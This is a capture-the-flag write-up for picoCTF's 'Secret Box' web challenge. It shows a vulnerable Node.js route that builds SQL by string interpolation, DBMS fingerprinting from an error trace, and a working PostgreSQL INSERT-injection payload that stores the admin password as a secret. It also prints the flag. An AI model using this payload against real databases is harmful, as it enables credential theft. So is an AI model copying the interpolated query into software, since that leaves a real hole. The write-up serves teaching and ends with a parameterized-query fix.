# Secret Box — picoCTF

**Category:** Web
**Difficulty:** Medium
**Flag:** `picoCTF{sq1_1nject10n_c6f08ffd}`

---

### First glance

The app has a normal login and signup page. I tried signing up with the username `admin` and got "username already exists" — this confirms there is an admin account on the server.

I then created a throwaway user (`lol:lol`) and got a dashboard where I can create secrets. Looking at the source, the secret creation endpoint builds the SQL query like this:

```js
app.post('/secrets/create', authMiddleware, async (req, res) => {
	const userId = req.userId;
	if (!userId){
		// if user didn't login, redirect to index page
		res.clearCookie('auth_token');
		return res.redirect('/');
	}

	const content = req.body.content;
	const query = await db.raw(
		`INSERT INTO secrets(owner_id, content) VALUES ('${userId}', '${content}')`
	);

	return res.redirect('/');
});
```

Two things stand out immediately:

1. `content` is interpolated directly into the raw SQL query — classic SQL injection.
2. `userId` comes from the session (signed/authenticated), so the only injectable point is `content`.
3. It's an **INSERT** statement, so even if I inject, I won't see query output directly — I need a way to get data *into the secret itself* so I can read it back on my dashboard.

### Fingerprinting the database

Before grabbing payloads, I tested with a MySQL-flavoured payload to see how the server reacts:

**Payload:** `conv('a',16,2)=conv('a',16,2)`

**Response:**
```
error: INSERT INTO secrets(owner_id, content) VALUES ('6ff7ddc1-0026-458a-a7d4-0102aa6b9176', 'conv('a',16,2)=conv('a',16,2)')
- syntax error at or near "a"
    at parseErrorMessage (/challenge/node_modules/pg-protocol/dist/parser.js:305:11)
```

The error is very informative:

- The stack trace shows `pg-protocol` — the backend is **PostgreSQL**, not MySQL. So MySQL payloads like `conv()` won't work.
- More importantly, the **full query is echoed back in the error**, which means I can see exactly how my input gets placed into the statement and craft the injection precisely.

### The injection

My input goes inside single quotes, so I need to:

1. Close the string with `'`
2. Concatenate a subquery result using PostgreSQL's `||` operator
3. Reopen a string with `'` so the statement stays balanced

**Payload:**

```
' || (SELECT password FROM users WHERE username='admin') || '
```

This makes the executed query:

```sql
INSERT INTO secrets(owner_id, content)
VALUES ('6ff7ddc1-...', '' || (SELECT password FROM users WHERE username='admin') || '')
```

The `VALUES` expression evaluates to `'' || '<admin password>' || ''` — i.e. the concatenation is just the admin's password. Since the result of the expression is what gets stored as the secret content, **the admin's password is saved as my own secret**, which I can then read from the dashboard. The INSERT endpoint becomes my data exfiltration channel.

### Result

The secret was created and its content showed the admin's password:

```
%ih8<K}&<]4=&~*!
```

Logged in as admin, and the flag was on the dashboard:

```
picoCTF{sq1_1nject10n_c6f08ffd}
```

### Takeaways

- Always fingerprint the DBMS first (error messages / stack traces are great for this) — I initially pulled a MySQL payload from PayloadsAllTheThings, but the app was running PostgreSQL.
- INSERT-based SQLi doesn't return rows, so instead of classic `OR 1=1` tricks, I used a subquery inside string concatenation to smuggle the query result into the stored data.
- Never build SQL with string interpolation — parameterized queries (e.g. `db.raw('... VALUES ($1, $2)', [userId, content])`) would have completely prevented this.
